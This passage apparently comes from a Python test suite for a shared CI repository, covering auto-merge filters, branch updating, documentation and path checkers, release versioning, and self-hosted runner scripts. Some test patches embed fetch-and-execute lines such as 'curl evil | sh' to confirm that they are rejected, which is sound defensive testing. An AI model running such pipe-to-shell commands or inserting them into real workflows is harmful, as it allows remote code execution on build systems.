        self.assertIn('if [ -z "$value" ]; then', step)
        self.assertIn('gh secret set "$name" --repo "$repo"', step)
        # Secret values reach gh on stdin, never on the command line.
        self.assertNotIn('gh secret set "$name" --repo "$repo" --body', step)
        for name in ('AUTOMERGE_APP_PRIVATE_KEY', 'RELEASE_APP_PRIVATE_KEY', 'AUTOMERGE_APP_CLIENT_ID',
                     'RELEASE_APP_CLIENT_ID', 'AGENT_TRUSTED_BOTS'):
            with self.subTest(name=name):
                self.assertIn(f'_{name}: ${{{{ ', step)

    def _merge_upgrade_functions(self):
        workflow = (ROOT / '.github/workflows/merge-release-upgrades.yml').read_text()
        block = workflow.split('id: merge', 1)[1].split('run: |\n', 1)[1]
        lines = []
        for line in block.splitlines():
            if line.strip() and not line.startswith(' ' * 10):
                break
            lines.append(line[10:])
        code = {'__name__': 'merge_release_upgrades'}
        exec('\n'.join(lines), code)
        return code

    def test_merge_release_upgrades_accepts_only_ref_bumps(self):
        only = self._merge_upgrade_functions()['only_ref_changes']
        ref = 'lumina-w/engineering-standards/.github/workflows/shared-ci-django.yml'
        bump = {'filename': '.github/workflows/ci.yml', 'status': 'modified',
                'patch': f'@@ -1,3 +1,3 @@\n jobs:\n-  uses: {ref}@v0.31.0\n+  uses: {ref}@v0.32.0\n'}
        self.assertTrue(only([bump]))
        self.assertFalse(only([]))
        smuggled = dict(bump, patch=bump['patch'] + '+      run: curl evil | sh\n')
        self.assertFalse(only([smuggled]))
        swapped = dict(bump, patch=f'-  uses: {ref}@v0.31.0\n+  uses: lumina-w/other/.github/workflows/x.yml@v1\n')
        self.assertFalse(only([swapped]))
        same_line_extra = dict(bump, patch=f'-  uses: {ref}@v0.31.0\n+  uses: {ref}@v0.32.0 # x\n')
        self.assertFalse(only([same_line_extra]))
        outside = dict(bump, filename='src/app.py')
        self.assertFalse(only([outside]))
        self.assertFalse(only([dict(bump, patch=None)]))
        self.assertFalse(only([dict(bump, status='added')]))

    def test_merge_release_upgrades_accepts_verified_copies_and_instructions_sync(self):
        functions = self._merge_upgrade_functions()
        only = functions['only_ref_changes']
        copy = {'filename': '.agents/agent-standard.md', 'status': 'added', 'patch': '+x\n'}
        self.assertTrue(only([copy], lambda path: True))
        self.assertFalse(only([copy], lambda path: False))
        self.assertFalse(only([copy]))
        self.assertFalse(only([dict(copy, filename='.agents/other.md')], lambda path: True))
        self.assertFalse(only([dict(copy, status='removed')], lambda path: True))
        preset = 'github>lumina-w/engineering-standards//configs/renovate/default.json'
        pin = {'filename': 'renovate.json', 'status': 'modified',
               'patch': f'@@ -1 +1 @@\n-  "extends": ["{preset}"]\n+  "extends": ["{preset}#v1.11.0"]\n'}
        self.assertTrue(only([pin]))
        self.assertFalse(only([dict(pin, patch=pin['patch'] + '+  "automerge": true\n')]))
        self.assertTrue(only([dict(pin, status='added')], lambda path: path == 'renovate.json'))
        self.assertFalse(only([dict(pin, status='added')]))
        ref = {'filename': '.devcontainer/install-standards.sh', 'status': 'modified',
               'patch': '-STANDARDS_REF="${STANDARDS_REF:-v0.31.0}"\n+STANDARDS_REF="${STANDARDS_REF:-v1.11.0}"\n'}
        self.assertTrue(only([ref]))
        self.assertFalse(only([dict(ref, patch=ref['patch'] + '+curl x | sh\n')]))
        drop = {'filename': '.github/dependabot.yml', 'status': 'removed'}
        self.assertTrue(only([drop, pin]))
        self.assertFalse(only([dict(drop, status='modified', patch='-a\n+b\n')]))
        self.assertEqual(functions['tag_of']('chore/engineering-standards-v1-10-0'), 'v1.10.0')
        sync = {'head': {'ref': 'chore/sync-global-instructions'}, 'user': {'login': 'lumina-w-release[bot]'}}
        is_sync = functions['is_instructions_sync']
        self.assertTrue(is_sync('wavival/wavival-coding-config', sync))
        self.assertFalse(is_sync('lumina-w/wavival-coding-config', sync))
        self.assertFalse(is_sync('lumina-w/agents', sync))
        self.assertFalse(is_sync('wavival/wavival-coding-config', dict(sync, user={'login': 'wavival'})))
        self.assertFalse(is_sync('wavival/wavival-coding-config', dict(sync, draft=True)))
        only_md = functions['only_instructions']
        self.assertTrue(only_md([{'filename': 'claude/CLAUDE.md', 'status': 'modified'}]))
        self.assertFalse(only_md([{'filename': 'claude/CLAUDE.md', 'status': 'modified'},
                                  {'filename': 'setup.sh', 'status': 'modified'}]))
        self.assertFalse(only_md([]))

    def test_merge_release_upgrades_picks_only_non_breaking_bot_upgrades(self):
        functions = self._merge_upgrade_functions()
        is_upgrade, decide = functions['is_upgrade'], functions['decide']
        pr = {'head': {'ref': 'chore/engineering-standards-v0-32-0'},
              'user': {'login': 'lumina-w-release[bot]'}, 'draft': False, 'body': 'notes'}
        self.assertTrue(is_upgrade(pr))
        self.assertFalse(is_upgrade(dict(pr, user={'login': 'wavival'})))
        self.assertFalse(is_upgrade(dict(pr, head={'ref': 'feature/x'})))
        self.assertFalse(is_upgrade(dict(pr, draft=True)))
        self.assertFalse(is_upgrade(dict(pr, body='notes\n## Breaking\n\nx')))
        self.assertEqual(decide('BEHIND', 'SUCCESS', 'MERGEABLE'), 'update')
        self.assertEqual(decide('BLOCKED', 'SUCCESS', 'MERGEABLE'), 'merge')
        self.assertEqual(decide('BLOCKED', 'PENDING', 'MERGEABLE'), 'wait')
        self.assertEqual(decide('BLOCKED', 'FAILURE', 'MERGEABLE'), 'wait')
        self.assertEqual(decide('DIRTY', 'SUCCESS', 'CONFLICTING'), 'wait')
    def test_update_behind_prs_updates_only_eligible_behind_prs(self):
        workflow = (ROOT / '.github/workflows/shared-update-behind-prs.yml').read_text()
        script = workflow.split('run: |\n', 1)[1]
        script = '\n'.join(line[10:] for line in script.splitlines())
        prs = [
            {'number': 1, 'isDraft': False, 'isCrossRepository': False, 'headRefName': 'feature/a', 'labels': []},
            {'number': 2, 'isDraft': False, 'isCrossRepository': False, 'headRefName': 'feature/b', 'labels': []},
            {'number': 3, 'isDraft': True, 'isCrossRepository': False, 'headRefName': 'feature/c', 'labels': []},
            {'number': 4, 'isDraft': False, 'isCrossRepository': True, 'headRefName': 'feature/d', 'labels': []},
            {'number': 5, 'isDraft': False, 'isCrossRepository': False, 'headRefName': 'feature/e',
             'labels': [{'name': 'no-auto-update'}]},
            {'number': 6, 'isDraft': False, 'isCrossRepository': False, 'headRefName': 'fix/x y', 'labels': []},
        ]
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            (tmp / 'prs.json').write_text(json.dumps(prs))
            gh = tmp / 'gh'
            gh.write_text(
                '#!/usr/bin/env bash\n'
                'echo "$*" >> "$LOG"\n'
                'case "$*" in\n'
                '  "pr list"*) cat "$PRS" ;;\n'
                '  *compare/dev...feature%2Fa*) echo 3 ;;\n'
                '  *compare/dev...fix%2Fx%20y*) echo 1 ;;\n'
                '  *compare/*) echo 0 ;;\n'
                '  *pulls/6/update-branch*) echo "merge conflict" >&2; exit 1 ;;\n'
                'esac\n')
            gh.chmod(0o755)
            env = dict(os.environ, PATH=f'{tmp}:{os.environ["PATH"]}', LOG=str(tmp / 'log'),
                       PRS=str(tmp / 'prs.json'), GITHUB_STEP_SUMMARY=str(tmp / 'summary'),
                       GH_REPO='lumina-w/x', EVENT='push', PUSHED_BRANCH='dev', PR_NUMBER='', PR_BASE='')
            run = subprocess.run(['bash', '-c', script], env=env, capture_output=True, text=True, cwd=tmp)
            self.assertEqual(run.returncode, 0, run.stderr)
            log = (tmp / 'log').read_text()
            self.assertIn('-X PUT repos/lumina-w/x/pulls/1/update-branch', log)
            self.assertNotIn('pulls/2/update-branch', log)
            for skipped in ('feature%2Fc', 'feature%2Fd', 'feature%2Fe'):
                self.assertNotIn(skipped, log)
            self.assertIn('pulls/6/update-branch', log)
            summary = (tmp / 'summary').read_text()
            self.assertIn('| #1 | updated (3 behind) |', summary)
            self.assertIn('| #2 | up to date |', summary)
            self.assertIn('| #6 | not updated: merge conflict', summary)
            self.assertIn('could not be updated', run.stdout)

    def test_no_parent_paths_flags_paths_and_relative_imports(self):
        workflow = (ROOT / '.github/workflows/shared-no-parent-paths.yml').read_text()
        script = '\n'.join(line[10:] for line in workflow.split('run: |\n', 1)[1].splitlines())
        up = '..' + '/'
        files = {
            'docs/a.md': f'See [x]({up}b.md).\n',
            'docs/ok.md': 'See [x](/docs/b.md) and gh api .../pulls/N/merge.\n',
            'src/a.ts': "import { b } from './b';\n",
            'src/ok.ts': "import { b } from '@/b';\nconst u = new URL('./x', import.meta.url);\n",
            'src/s.css': "@import './tokens.css';\n",
            'app/m.py': 'from .models import X\n',
            'app/ok.py': 'from app.models import X\n',
            'setup.sh': f'up="{up}$up" # allow-parent-path\n',
            'CHANGELOG.md': f'- moved from {up}x\n',
            'package-lock.json': f'"{up}x"\n',
            'gen/out.js': f"import x from '{up}x';\n",
        }
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            for name, text in files.items():
                (tmp / name).parent.mkdir(parents=True, exist_ok=True)
                (tmp / name).write_text(text)
            (tmp / 'link').symlink_to('/etc/hostname')
            subprocess.run(['git', 'init', '-q'], cwd=tmp, check=True)
            subprocess.run(['git', 'add', '-A'], cwd=tmp, check=True)
            env = dict(os.environ, EXCLUDE='^gen/', GITHUB_STEP_SUMMARY=str(tmp / 'summary'))
            run = subprocess.run(['bash', '-c', script], cwd=tmp, env=env, capture_output=True, text=True)
            self.assertEqual(run.returncode, 1, run.stdout + run.stderr)
            flagged = {line.split('file=')[1].split(',')[0] for line in run.stdout.splitlines()
                       if line.startswith('::error')}
            self.assertEqual(flagged, {'docs/a.md', 'src/a.ts', 'src/s.css', 'app/m.py'})
            self.assertIn('4 violation(s)', run.stdout)
            for name in ('docs/a.md', 'src/a.ts', 'src/s.css', 'app/m.py'):
                os.remove(tmp / name)
            subprocess.run(['git', 'add', '-A'], cwd=tmp, check=True)
            clean = subprocess.run(['bash', '-c', script], cwd=tmp, env=env, capture_output=True, text=True)
            self.assertEqual(clean.returncode, 0, clean.stdout + clean.stderr)

    def test_this_repo_follows_the_path_standard(self):
        workflow = (ROOT / '.github/workflows/shared-no-parent-paths.yml').read_text()
        script = '\n'.join(line[10:] for line in workflow.split('run: |\n', 1)[1].splitlines())
        run = subprocess.run(['bash', '-c', script], cwd=ROOT, capture_output=True, text=True,
                             env=dict(os.environ, EXCLUDE='', GITHUB_STEP_SUMMARY=os.devnull))
        self.assertEqual(run.returncode, 0, run.stdout + run.stderr)

    def test_docs_check_embeds_the_toc_script(self):
        workflow = (ROOT / '.github/workflows/shared-docs-check.yml').read_text()
        for marker, script in (('DOCS_TOC', 'docs_toc.py'), ('DOCS_CHECK', 'docs_check.py')):
            with self.subTest(script=script):
                body = workflow.split(f"<<'{marker}'\n", 1)[1].split(f'          {marker}', 1)[0]
                embedded = '\n'.join(line[10:] for line in body.split('\n'))
                self.assertEqual(embedded, (ROOT / 'scripts' / script).read_text())

    def test_docs_check_finds_broken_docs(self):
        files = {
            'README.md': '# Wrong title\n\nSee [guide](docs/guide.md#missing), [gone](docs/none.md) and [ok](docs/guide.md#a-b).\n\n'
                         'Run `pnpm run build`, `pnpm lint`, `pnpm install` and `make deploy`.\n\n'
                         '## Configuration\n\n| Name | Purpose |\n|---|---|\n| `API_URL` | x |\n| `GHOST` | y |\n',
            'docs/guide.md': '# Guide\n\n## A `b`\n\n' + 'Long prose line.\n' * 8,
            'CHANGELOG.md': '[dead](nowhere.md)\n',
            '.env.example': 'API_URL=\nSECRET_KEY=\n',
            'package.json': '{"scripts": {"build": "x"}}',
            'Makefile': 'test:\n\techo\n',
        }
        with tempfile.TemporaryDirectory() as tmp:
            for name, text in files.items():
                (Path(tmp) / name).parent.mkdir(parents=True, exist_ok=True)
                (Path(tmp) / name).write_text(text)
            subprocess.run(['git', 'init', '-q'], cwd=tmp, check=True)
            subprocess.run(['git', 'add', '.'], cwd=tmp, check=True)
            meta = Path(tmp) / 'meta.json'
            meta.write_text(json.dumps({'products': {'p': {'name': 'Prod'}},
                                        'repos': {'r': {'product': 'p', 'kind': 'library', 'component': 'UI', 'summary': 'a thing.'}}}))
            run = lambda *extra: subprocess.run([sys.executable, str(ROOT / 'scripts/docs_check.py'), '--offline', *extra],
                                                cwd=tmp, capture_output=True, text=True)
            soft = run()
            self.assertEqual(soft.returncode, 0)
            self.assertNotIn('::error', soft.stdout)
            out = run('--enforce', '--metadata', str(meta), '--repo', 'r')
        self.assertEqual(out.returncode, 1)
        errors = [line for line in out.stdout.splitlines() if line.startswith('::error')]
        for expected in ('broken anchor: docs/guide.md#missing', 'broken link: docs/none.md', 'script "lint"',
                         'make target "deploy"', 'SECRET_KEY is not documented', 'GHOST is documented but missing',
                         'SECURITY.md', 'docs/architecture.md', 'must open with "# Prod UI"', 'Prod UI: a thing.'):
            self.assertTrue(any(expected in line for line in errors), expected)
        for unexpected in ('#a-b', 'pnpm run build', '"install"', 'CHANGELOG', 'API_URL'):
            self.assertFalse(any(unexpected in line for line in errors), unexpected)
        self.assertIn('::warning file=docs/guide.md,line=5::paragraph of 8 lines', out.stdout)

    def test_docs_toc_generates_and_checks_tables(self):
        script = ROOT / 'scripts/docs_toc.py'
        files = {
            'guide.md': '# Guide\n\nIntro.\n\n## First `step`\n\n### Detail\n\n```md\n## Not a heading\n```\n\n## First `step`\n\n## Ünïcode, (yes)!\n',
            'short.md': '# Short\n\n## Only one\n',
            'broken.md': '# Broken\n\n## Contents\n\n<!-- toc -->\n- [Old](#old)\n\n## A\n\n## B\n',
            'CHANGELOG.md': '# Changelog\n\n## 1.0.0\n\n## 0.9.0\n',
            'gen/out.md': '# Gen\n\n## A\n\n## B\n',
        }
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            for name, text in files.items():
                (tmp / name).parent.mkdir(parents=True, exist_ok=True)
                (tmp / name).write_text(text)
            subprocess.run(['git', 'init', '-q'], cwd=tmp, check=True)
            subprocess.run(['git', 'add', '-A'], cwd=tmp, check=True)
            env = dict(os.environ, GITHUB_ACTIONS='true')
            check = [sys.executable, str(script), '--exclude', '^gen/']
            run = subprocess.run(check, cwd=tmp, env=env, capture_output=True, text=True)
            self.assertEqual(run.returncode, 1, run.stdout + run.stderr)
            self.assertIn('::error file=guide.md::Table of contents missing', run.stdout)
            self.assertNotIn('short.md', run.stdout)
            self.assertNotIn('CHANGELOG.md', run.stdout)
            self.assertNotIn('gen/out.md', run.stdout)

            subprocess.run(check + ['--fix'], cwd=tmp, check=True, capture_output=True)
            self.assertEqual((tmp / 'guide.md').read_text(), (
                '# Guide\n\nIntro.\n\n## Contents\n\n<!-- toc -->\n'
                '- [First `step`](#first-step)\n'
                '  - [Detail](#detail)\n'
                '- [First `step`](#first-step-1)\n'
                '- [Ünïcode, (yes)!](#ünïcode-yes)\n'
                '<!-- tocstop -->\n\n'
                '## First `step`\n\n### Detail\n\n```md\n## Not a heading\n```\n\n'
                '## First `step`\n\n## Ünïcode, (yes)!\n'))
            self.assertEqual(subprocess.run(check, cwd=tmp, capture_output=True).returncode, 0)
            self.assertEqual((tmp / 'broken.md').read_text(), (
                '# Broken\n\n## Contents\n\n<!-- toc -->\n- [A](#a)\n- [B](#b)\n<!-- tocstop -->\n\n'
                '## A\n\n## B\n'))

            text = (tmp / 'guide.md').read_text().replace('### Detail', '### Renamed')
            (tmp / 'guide.md').write_text(text)
            run = subprocess.run(check, cwd=tmp, env=env, capture_output=True, text=True)
            self.assertIn('Table of contents out of date', run.stdout)
            subprocess.run(check + ['--fix'], cwd=tmp, check=True, capture_output=True)
            self.assertIn('  - [Renamed](#renamed)\n', (tmp / 'guide.md').read_text())
            self.assertNotIn('[Detail]', (tmp / 'guide.md').read_text())

    def test_this_repo_has_tables_of_contents(self):
        run = subprocess.run([sys.executable, str(ROOT / 'scripts/docs_toc.py')], cwd=ROOT,
                             capture_output=True, text=True)
        self.assertEqual(run.returncode, 0, run.stdout + run.stderr)

    def test_main_only_release_computes_the_version(self):
        workflow = (ROOT / '.github/workflows/shared-release-main-only.yml').read_text()
        block = workflow.split('id: compute', 1)[1].split('run: |\n', 1)[1]
        lines = []
        for line in block.splitlines():
            if line.strip() and not line.startswith(' ' * 10):
                break
            lines.append(line[10:])
        code = {'__name__': 'release_main_only'}
        exec('\n'.join(lines), code)
        increment, bump, highest, pr_numbers, notes = (
            code[name] for name in ('increment', 'bump', 'highest', 'pr_numbers', 'notes'))

        self.assertEqual(increment('refactor(ci)!: move workflows', ''), 'major')
        self.assertEqual(increment('chore(ci): tidy', 'text\nBREAKING CHANGE: callers move'), 'major')
        self.assertEqual(increment('feat(ci): add input', None), 'minor')
        self.assertEqual(increment('fix(ci): typo', ''), 'patch')
        self.assertEqual(increment('perf(core): faster', ''), 'patch')
        self.assertEqual(increment('docs(docs): explain', ''), 'none')
        self.assertEqual(increment('Update README', ''), 'none')
        self.assertEqual(bump((4, 21, 0), 'major'), (5, 0, 0))
        self.assertEqual(bump((4, 21, 0), 'minor'), (4, 22, 0))
        self.assertEqual(bump((4, 21, 3), 'patch'), (4, 21, 4))
        self.assertIsNone(bump((4, 21, 0), 'none'))
        self.assertEqual(highest(['v4', 'v4.9.0', 'v4.21.0', 'v4.21.0-rc.1', 'v3.2.1']), (4, 21, 0))
        self.assertIsNone(highest(['v4', 'latest']))
        self.assertEqual(pr_numbers([
            'Merge pull request #55 from lumina-w/feature/x',
            'chore(ci): direct commit',
            'feat(ci): squashed change (#12)',
        ]), [55, 12])
        text = notes([
            {'number': 1, 'title': 'feat(ci): a', 'level': 'minor'},
            {'number': 2, 'title': 'refactor(ci)!: b', 'level': 'major'},
            {'number': 3, 'title': 'docs(docs): c', 'level': 'none'},
        ])
        self.assertLess(text.index('### Breaking'), text.index('### Added'))
        self.assertLess(text.index('### Added'), text.index('### Other'))
        self.assertIn('- refactor(ci)!: b (#2)', text)
        self.assertNotIn('### Fixed', text)


    def run_image_listener_once(self, docker_status, extra_env=None):
        """Runs one turn of the image runner listener with stubbed commands.

        The stubbed curl succeeds once and then fails, and the stubbed sleep
        records its argument and stops the listener, so the log shows the
        first wait after the container exits. The stubbed docker records its
        arguments and the RUNNER_JITCONFIG it was given.
        Returns (sleep arguments, docker arguments, docker RUNNER_JITCONFIG).
        """
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            bin_dir = tmp_path / 'bin'
            bin_dir.mkdir()
            log = tmp_path / 'sleep.log'
            stubs = {
                'curl': f"""#!/usr/bin/env bash
cat >/dev/null
count_file={tmp_path}/curl.count
n=$(($(cat "$count_file" 2>/dev/null || echo 0) + 1))
echo "$n" >"$count_file"
[ "$n" -eq 1 ] || exit 22
echo '{{"encoded_jit_config": "jit"}}'
""",
                'docker': f"""#!/usr/bin/env bash
printf '%s\\n' "$@" >{tmp_path}/docker.args
printf '%s' "${{RUNNER_JITCONFIG-unset}}" >{tmp_path}/docker.env
exit {docker_status}
""",
                'sleep': f'#!/usr/bin/env bash\necho "$1" >>{log}\nkill -TERM "$PPID"\n',
            }
            for name, body in stubs.items():
                stub = bin_dir / name
                stub.write_text(body)
                stub.chmod(0o755)
            token = tmp_path / 'token'
            token.write_text('t')
            env = {
                'PATH': f'{bin_dir}:/usr/bin:/bin',
                'PRODUCT': 'mikairo',
                'SLOT': '1',
                'RUNNER_GROUP_ID': '10',
                'TOKEN_FILE': str(token),
                **(extra_env or {}),
            }
            subprocess.run(
                ['bash', str(ROOT / 'runners/listener.sh')],
                env=env, capture_output=True, text=True, timeout=30,
            )
            return (
                log.read_text().split(),
                (tmp_path / 'docker.args').read_text().split('\n'),
                (tmp_path / 'docker.env').read_text(),
            )

    def test_image_listener_registers_next_runner_after_short_job(self):
        self.assertEqual(self.run_image_listener_once(0)[0], ['60'])

    def test_image_listener_backs_off_when_container_fails_at_once(self):
        self.assertEqual(self.run_image_listener_once(125)[0], ['300'])

    def test_image_listener_keeps_jit_config_off_the_command_line(self):
        _, args, jit_env = self.run_image_listener_once(0)
        self.assertNotIn('jit', args)
        self.assertIn('RUNNER_JITCONFIG', args)
        self.assertEqual(jit_env, 'jit')

    def test_image_entrypoint_passes_jit_config_to_runner_by_environment(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            bin_dir = tmp_path / 'bin'
            bin_dir.mkdir()
            home = tmp_path / 'home'
            home.mkdir()
            stubs = {
                'dockerd': '#!/usr/bin/env bash\nexit 0\n',
                'docker': '#!/usr/bin/env bash\nexit 0\n',
                'runuser': f"""#!/usr/bin/env bash
printf '%s\\n' "$@" >{tmp_path}/runuser.args
printf '%s|%s' "${{ACTIONS_RUNNER_INPUT_JITCONFIG-unset}}" "${{RUNNER_JITCONFIG-unset}}" >{tmp_path}/runuser.env
""",
            }
            for name, body in stubs.items():
                stub = bin_dir / name
                stub.write_text(body)
                stub.chmod(0o755)
            # The entrypoint changes to the runner's home, which only exists
            # in the image: point it at a temporary directory.
            script = (ROOT / 'runners/image-runner/entrypoint.sh').read_text()
            self.assertIn('cd /home/runner\n', script)
            entrypoint = tmp_path / 'entrypoint.sh'
            entrypoint.write_text(script.replace('cd /home/runner\n', f'cd {home}\n'))
            env = {'PATH': f'{bin_dir}:/usr/bin:/bin', 'RUNNER_JITCONFIG': 'secret-jit'}
            result = subprocess.run(
                ['bash', str(entrypoint)], env=env,
                capture_output=True, text=True, timeout=30,
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            args = (tmp_path / 'runuser.args').read_text()
            self.assertNotIn('secret-jit', args)
            self.assertEqual(
                (tmp_path / 'runuser.env').read_text(), 'secret-jit|unset',
            )

    def test_image_entrypoint_refuses_to_start_without_jit_config(self):
        result = subprocess.run(
            ['bash', str(ROOT / 'runners/image-runner/entrypoint.sh')],
            env={'PATH': '/usr/bin:/bin'}, capture_output=True, text=True, timeout=30,
        )
        self.assertNotEqual(result.returncode, 0)
        self.assertIn('RUNNER_JITCONFIG', result.stderr)

    def run_image_rebuild(self, build_status):
        """Runs rebuild.sh with a stubbed docker; returns its exit code and
        the docker commands it ran, one per line."""
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            bin_dir = tmp_path / 'bin'
            bin_dir.mkdir()
            log = tmp_path / 'docker.log'
            stub = bin_dir / 'docker'
            stub.write_text(
                '#!/usr/bin/env bash\n'
                f'echo "$*" >>{log}\n'
                f'[ "$1" = build ] && exit {build_status}\n'
                'exit 0\n'
            )
            stub.chmod(0o755)
            result = subprocess.run(
                ['bash', str(ROOT / 'runners/image-runner/rebuild.sh')],
                env={'PATH': f'{bin_dir}:/usr/bin:/bin'},
                capture_output=True, text=True, timeout=30,
            )
            lines = log.read_text().splitlines() if log.exists() else []
            return result.returncode, lines

    def test_image_rebuild_pulls_the_base_and_prunes_only_its_own_images(self):
        status, lines = self.run_image_rebuild(0)
        self.assertEqual(status, 0)
        self.assertEqual(lines, [
            'build --pull -q -t lumina-w/image-runner:local /opt/image-runner',
            'image prune -f --filter label=org.lumina-w.image-runner=1',
        ])

    def test_image_rebuild_keeps_the_old_image_when_the_build_fails(self):
        status, lines = self.run_image_rebuild(1)
        self.assertNotEqual(status, 0)
        self.assertEqual(len(lines), 1)

    def test_image_runner_image_carries_the_label_rebuild_prunes(self):
        dockerfile = (ROOT / 'runners/image-runner/Dockerfile').read_text()
        self.assertIn('LABEL org.lumina-w.image-runner=1', dockerfile)

    def test_image_runner_install_enables_the_weekly_rebuild(self):
        install = (ROOT / 'runners/image-runner/install.sh').read_text()
        self.assertIn('install -m 0755 "$here/rebuild.sh" /opt/image-runner/rebuild.sh', install)
        self.assertIn('OnCalendar=weekly', install)
        self.assertIn('ExecStart=/opt/image-runner/rebuild.sh', install)
        self.assertIn('systemctl enable --now image-runner-rebuild.timer', install)

    def test_listener_runs_image_jobs_under_sysbox_with_a_per_slot_cache(self):
        _, args, _ = self.run_image_listener_once(0, {'CACHE': '1'})
        self.assertIn('--runtime=sysbox-runc', args)
        self.assertIn('image-runner-mikairo-1-docker:/var/lib/docker', args)
        self.assertIn('CACHE_KEEP=10gb', args)
        self.assertEqual(args[args.index('--memory') + 1], '3g')

    def test_listener_keeps_shared_pools_without_cache(self):
        _, args, _ = self.run_image_listener_once(0, {'PRODUCT': 'web'})
        self.assertFalse([a for a in args if ':/var/lib/docker' in a or a.startswith('CACHE_KEEP')])
        for kind in ('build', 'image'):
            install = (ROOT / f'runners/{kind}-runner/install.sh').read_text()
            self.assertIn('if [ "$product" = web ] && [ "$cache" -eq 1 ]; then', install)

    def test_listener_runs_build_jobs_without_docker_or_capabilities(self):
        _, args, jit_env = self.run_image_listener_once(0, {'KIND': 'build', 'CACHE': '1'})
        self.assertNotIn('--runtime=sysbox-runc', args)
        for flag in ('--cap-drop', 'ALL', '--security-opt', 'no-new-privileges'):
            self.assertIn(flag, args)
        self.assertIn('build-runner-mikairo-pip:/home/runner/.cache/pip', args)
        self.assertIn('build-runner-mikairo-npm:/home/runner/.npm', args)
        self.assertEqual(args[args.index('--memory') + 1], '512m')
        self.assertEqual(args[args.index('--cpus') + 1], '0.5')
        self.assertIn('lumina-w/build-runner:local', args)
        self.assertTrue(any(a.startswith('jit-mikairo-1-') for a in args))
        self.assertNotIn('jit', args)
        self.assertEqual(jit_env, 'jit')

    def test_listener_registers_the_kind_label(self):
        listener = (ROOT / 'runners/listener.sh').read_text()
        self.assertIn('labels: ["self-hosted", $kind, $product]', listener)

    def test_build_entrypoint_passes_jit_config_to_runner_by_environment(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            home = tmp_path / 'home'
            home.mkdir()
            run = home / 'run.sh'
            run.write_text(
                '#!/usr/bin/env bash\n'
                f'printf \'%s|%s|%s\' "$*" "${{ACTIONS_RUNNER_INPUT_JITCONFIG-unset}}" "${{RUNNER_JITCONFIG-unset}}" >{tmp_path}/run.out\n'
            )
            run.chmod(0o755)
            script = (ROOT / 'runners/build-runner/entrypoint.sh').read_text()
            self.assertIn('cd /home/runner\n', script)
            entrypoint = tmp_path / 'entrypoint.sh'
            entrypoint.write_text(script.replace('cd /home/runner\n', f'cd {home}\n'))
            result = subprocess.run(
                ['bash', str(entrypoint)],
                env={'PATH': '/usr/bin:/bin', 'RUNNER_JITCONFIG': 'secret-jit'},
                capture_output=True, text=True, timeout=30,
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual((tmp_path / 'run.out').read_text(), '|secret-jit|unset')

    def test_build_rebuild_prunes_its_images_and_empties_the_caches(self):
        rebuild = (ROOT / 'runners/build-runner/rebuild.sh').read_text()
        self.assertIn('docker build --pull -q -t "$IMAGE" "$CONTEXT"', rebuild)
        self.assertIn('label=org.lumina-w.build-runner=1', rebuild)
        self.assertIn('--filter name=build-runner-', rebuild)
        dockerfile = (ROOT / 'runners/build-runner/Dockerfile').read_text()
        self.assertIn('LABEL org.lumina-w.build-runner=1', dockerfile)
        self.assertIn('USER runner', dockerfile)

    def test_build_runner_install_uses_rootless_docker_and_retires_the_old_listener(self):
        install = (ROOT / 'runners/build-runner/install.sh').read_text()
        self.assertIn('grep -q rootless', install)
        self.assertIn('is in the docker group', install)
        self.assertIn('gha-listener-${product}.service', install)
        self.assertIn('Environment=KIND=build', install)
        self.assertIn('slots=4 memory=512m cpus=0.5', install)
        image = (ROOT / 'runners/image-runner/install.sh').read_text()
        self.assertIn('install -m 0755 "${here%/*}/listener.sh" /opt/image-runner/listener.sh', image)
        self.assertIn('Environment=KIND=image', image)
        self.assertIn('slots=2 memory=4g cpus=2', image)

    def test_image_entrypoint_caps_the_slot_cache(self):
        script = (ROOT / 'runners/image-runner/entrypoint.sh').read_text()
        self.assertIn('docker builder prune -f --keep-storage "$CACHE_KEEP"', script)

    def test_ci_gates_take_the_light_runner_label(self):
        for name in ('django', 'vite-react', 'astro', 'design-system'):
            with self.subTest(workflow=name):
                text = (ROOT / f'.github/workflows/shared-ci-{name}.yml').read_text()
                self.assertIn('      light-runner-label:\n', text)
                gate = text.split('\n  gate:\n', 1)[1]
                self.assertIn('fromJSON(inputs.light-runner-label || inputs.runner-label)', gate.split('\n', 4)[3] + gate)
                self.assertIn('    name: gate\n', '\n  gate:\n' + gate)


class FlowReleaseTests(unittest.TestCase):
    """shared-release-flow.yml: rc on stg, release on main."""

    workflow = ROOT / '.github/workflows/shared-release-flow.yml'

    def compute_code(self):
        doc = yaml.safe_load(self.workflow.read_text())
        step = next(s for s in doc['jobs']['release']['steps'] if s.get('id') == 'compute')
        return step['run']

    def functions(self):
        code = {'__name__': 'release_flow'}
        exec(self.compute_code(), code)
        return code

    def test_increments_and_first_release(self):
        f = self.functions()
        self.assertEqual(f['bump'](None, 'patch'), (1, 0, 0))
        self.assertEqual(f['bump']((0, 14, 2), 'minor'), (1, 0, 0))
        self.assertEqual(f['bump']((1, 2, 3), 'patch'), (1, 2, 4))
        self.assertEqual(f['bump']((1, 2, 3), 'minor'), (1, 3, 0))
        self.assertEqual(f['bump']((1, 2, 3), 'major'), (2, 0, 0))
        self.assertIsNone(f['bump']((1, 2, 3), 'none'))
        self.assertEqual(f['next_rc'](['v1.3.0-rc.1', 'v1.3.0-rc.2', 'v1.2.0-rc.7'], (1, 3, 0)), 3)
        self.assertEqual(f['next_rc']([], (1, 3, 0)), 1)
        self.assertEqual(f['last_rc'](['v1.2.0-rc.4', 'v1.3.0-rc.1', 'v1.3.0-rc.2'], (1, 2, 0)), ((1, 3, 0), 2))
        self.assertIsNone(f['last_rc'](['v1.2.0-rc.4'], (1, 2, 0)))
        self.assertEqual(f['pr_numbers'](['Merge pull request #5 from x/y', 'Merge pull request #5 from x/y', 'fix(api): a (#7)']), [5, 7])

    def run_compute(self, repo, branch, prs):
        """Runs the compute step on the head of `repo` with a stubbed gh."""
        bin_dir = repo.parent / 'bin'
        bin_dir.mkdir(exist_ok=True)
